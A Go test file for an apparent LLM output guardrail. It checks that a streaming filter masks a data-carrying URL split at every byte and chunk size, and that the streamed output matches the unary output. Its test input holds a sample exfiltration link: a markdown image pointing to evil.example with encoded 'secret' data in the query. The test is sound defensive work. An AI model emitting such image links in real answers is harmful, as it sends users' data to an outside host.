package guardrail

import (
	"context"
	"strings"
	"testing"
)

// TestExfilURLStreamNeverReleasesADataURL: a URL longer than the window,
// whose query arrives after its host, is split at every byte and in chunks
// of several sizes. The client never gets a byte of the URL raw, and the
// streamed answer equals the unary one. A URL that carries no data is
// released as written once it is complete.
func TestExfilURLStreamNeverReleasesADataURL(t *testing.T) {
	row := exfilRow(t, ActionMask, "docs.example.com")
	path := strings.Repeat("segment/", 20)
	bad := "https://evil.example/" + path + "img.png?d=" + strings.Repeat("c2VjcmV0", 6)
	good := "https://docs.example.com/" + path + "?q=1"
	plain := "https://evil.example/" + path + "img.png"
	answer := strings.Repeat("lorem ipsum ", 12) + "![x](" + bad + ") and " + good + " and " + plain + " end"
	ref := &Pipeline{Stage: StageOutput, Rows: []*Row{row}}
	want, _ := ref.Check(context.Background(), answer)
	if strings.Contains(want, "evil.example/"+path+"img.png?") || !strings.Contains(want, good) || !strings.Contains(want, plain) {
		t.Fatalf("unary answer %q", want)
	}
	for split := 1; split < len(answer); split++ {
		for _, size := range []int{1, 7, 64} {
			p := &Pipeline{Stage: StageOutput, Rows: []*Row{row}, Collector: NewCollector()}
			f := p.NewStream()
			var got strings.Builder
			chunks := append(chunk(answer[:split], size), chunk(answer[split:], size)...)
			for _, c := range chunks {
				out, blocked := f.Push(context.Background(), c)
				if blocked != nil {
					t.Fatalf("blocked: %+v", blocked)
				}
				got.WriteString(out)
				// The data URL comes first: until its marker is out, no
				// byte of an evil.example URL may be.
				if s := got.String(); !strings.Contains(s, exfilMarker) && strings.Contains(s, "https://evil") {
					t.Fatalf("split %d size %d: the head of the data URL was released: %q", split, size, s)
				}
			}
			out, _ := f.Finish(context.Background())
			got.WriteString(out)
			if got.String() != want {
				t.Fatalf("split %d size %d: streamed %q, want %q", split, size, got.String(), want)
			}
		}
		if split > 200 {
			split += 5
		}
	}
}
